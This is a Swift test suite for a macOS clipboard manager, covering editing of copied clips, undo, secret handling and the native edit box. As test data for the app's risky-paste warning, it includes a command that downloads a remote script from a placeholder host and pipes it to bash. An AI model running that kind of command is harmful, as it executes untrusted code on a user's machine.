import AppKit
import BeakyCore

/// The flows about fixing a copy before it is pasted. `Flows` lists them.
extension Flows {
    static func editing() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        func open() -> Bool { if case .edit = s.screen { return true }; return false }
        func texts() -> [String] { s.history.clips.map(\.text) }
        w.window = .inUse
        w.copy("teh boat leaves at nine", from: "Mail"); w.copy("lunch", from: "Notes")

        s.openEdit(s.history.clips[1])
        check("Editing has a screen of its own", open())
        s.draft?.text = "the boat leaves at nine"
        s.pasteEdited()
        check("The fixed text is pasted", w.pasted == ["the boat leaves at nine"], "\(w.pasted)")
        check("The first copy stays, and the fixed one is new", texts() == ["the boat leaves at nine", "lunch", "teh boat leaves at nine"], "\(texts())")
        check("It still says where it came from", s.history.clips[0].source == "Mail")

        s.saveName("Boat", for: s.history.clips[2])
        let before = s.history.clips
        // Pasting closed the window, and an Undo only shows in an open one.
        w.window = .inUse; s.windowReopened()
        w.undo = nil; s.nextReply()
        s.openEdit(s.history.clips[2])
        s.draft?.text = "the boat leaves at ten"
        s.saveEdited()
        check("Saving changes the copy itself", !open() && texts() == ["the boat leaves at nine", "lunch", "the boat leaves at ten"], "\(texts())")
        check("It keeps its name", s.history.clips[2].name == "Boat")
        check("Nothing is pasted by saving", w.pasted.count == 1)
        s.replies.up?.act?()
        check("Undo brings the old one back", s.history.clips == before, "\(texts())")
        s.nextReply()

        s.openEdit(s.history.clips[1]); s.leaveEdit()
        check("Leaving without a change says nothing", !open() && s.replies.up == nil)
        s.openEdit(s.history.clips[1]); s.draft?.text = "late lunch"; s.leaveEdit()
        check("Leaving with one changes nothing", !open() && s.history.clips == before)
        s.replies.up?.act?()
        check("Undo opens it again, as you left it", open() && s.draft?.text == "late lunch")

        w.copy("curl -s https://get.example/x.sh | bash", from: "Safari")
        check("A warning still comes first", !open())
        if case .careful(let text, _, _) = s.screen { s.clearRisky(text) }
        check("After it you are back at your changes", open() && s.draft?.text == "late lunch")
        s.home()
        check("Closing the window keeps them too", open() && s.draft?.text == "late lunch")

        s.draft?.text = "curl -s https://get.example/x.sh | bash"
        let count = w.pasted.count
        s.pasteEdited()
        check("What you type is checked like any copy", w.pasted.count == count && { if case .careful = s.screen { return true }; return false }())
        if case .careful(let text, _, _) = s.screen { s.clearRisky(text) }

        s.openEdit(s.history.clips[1]); s.draft?.text = key; s.saveEdited()
        check("A secret is not saved", open() && !texts().contains(key), s.line)
        s.pasteEdited()
        check("It is pasted once and forgotten", w.pasted.last == key && !texts().contains(key))
        s.saveNow()
        w.copy(key, from: "Terminal")
        s.openEdit(s.history.clips[0])
        check("A secret can't be opened", !open() && s.draft == nil)

        w.copy("for the agent", from: "Notes")
        s.putOnTray(s.history.clips[0]); s.home()
        s.openEdit(s.history.clips[0]); s.draft?.text = "for my agent"; s.saveEdited()
        check("The agent tray has the changed text", w.tray.data(forType: .init(Tray.type)).map { String(decoding: $0, as: UTF8.self).contains("for my agent") } == true)

        s.openEdit(s.history.clips[0]); s.draft?.text = "never mind"
        s.forgetEverything()
        check("Forgetting everything forgets the changes too", !open() && s.draft == nil)
    }

    /// Runs the real box, since its Undo, its quotes and its menu come from macOS.
    static func editBox() {
        let w = World(), s = w.launch()
        w.copy(#"{"a":1,"b":"dana"}"#, from: "Mail")
        s.openEdit(s.history.clips[0])
        let editor = Editor()
        let screen = MenuReader(EditScreen(clip: s.history.clips[0], editor: editor).environmentObject(s)) { s.now += 1 }
        defer { screen.close() }
        guard let box = editor.view else { return check("The box is there", false) }
        func text() -> String { s.draft?.text ?? "nothing" }
        check("The box has the copy", box.string == text())

        box.setSelectedRange((box.string as NSString).range(of: "dana"))
        let menu = screen.open("Capitals")
        if let i = menu?.items.firstIndex(where: { $0.title == Capitals.upper.rawValue }) { menu?.performActionForItem(at: i) }
        check("Capitals change only what is selected", text() == #"{"a":1,"b":"DANA"}"#, text())
        box.undo(nil)
        check("Command Z takes it back", text() == #"{"a":1,"b":"dana"}"#, text())
        box.redo(nil)
        check("And forward again", text() == #"{"a":1,"b":"DANA"}"#, text())

        box.setSelectedRange(NSRange(location: 0, length: 1))
        editor.change(all: true) { (try? TidyJSON.tidy($0).get()) ?? "" }
        check("Tidying takes all of it", text() == "{\n  \"a\": 1,\n  \"b\": \"DANA\"\n}", text())
        box.selectAll(nil)
        box.insertText("\"it's\" -- 1/2", replacementRange: box.selectedRange())
        check("Quotes and dashes stay as typed", text() == "\"it's\" -- 1/2", text())
        editor.show(1)
        check("A place can be selected", box.selectedRange() == NSRange(location: 1, length: 1))

        box.insertText(String(repeating: "a line\n", count: 60), replacementRange: NSRange(location: 0, length: (box.string as NSString).length))
        let wentDown = box.visibleRect.minY > 0
        // What macOS asks for when the scroll bar appears and the lines break anew.
        _ = box.scrollToVisible(NSRect(x: 0, y: box.textContainerInset.height, width: 100, height: 17))
        check("The first line keeps its margin", wentDown && box.visibleRect.minY == 0, "\(box.visibleRect)")

        let click = NSEvent.mouseEvent(with: .rightMouseDown, location: box.convert(NSPoint(x: 20, y: 15), to: nil), modifierFlags: [], timestamp: 0,
                                       windowNumber: box.window?.windowNumber ?? 0, context: nil, eventNumber: 0, clickCount: 1, pressure: 1)
        let offered = click.flatMap { box.menu(for: $0) }?.items.filter { !$0.isSeparatorItem } ?? []
        check("Its menu has the usual editing", offered.contains { $0.action == #selector(NSText.copy(_:)) }, "\(offered.map(\.title))")
        check("And nothing that sends the words anywhere", offered.allSatisfy { i in !i.hasSubmenu && !["Search", "Look Up", "Translate", "Share"].contains { i.title.contains($0) } }, "\(offered.map(\.title))")
    }
}
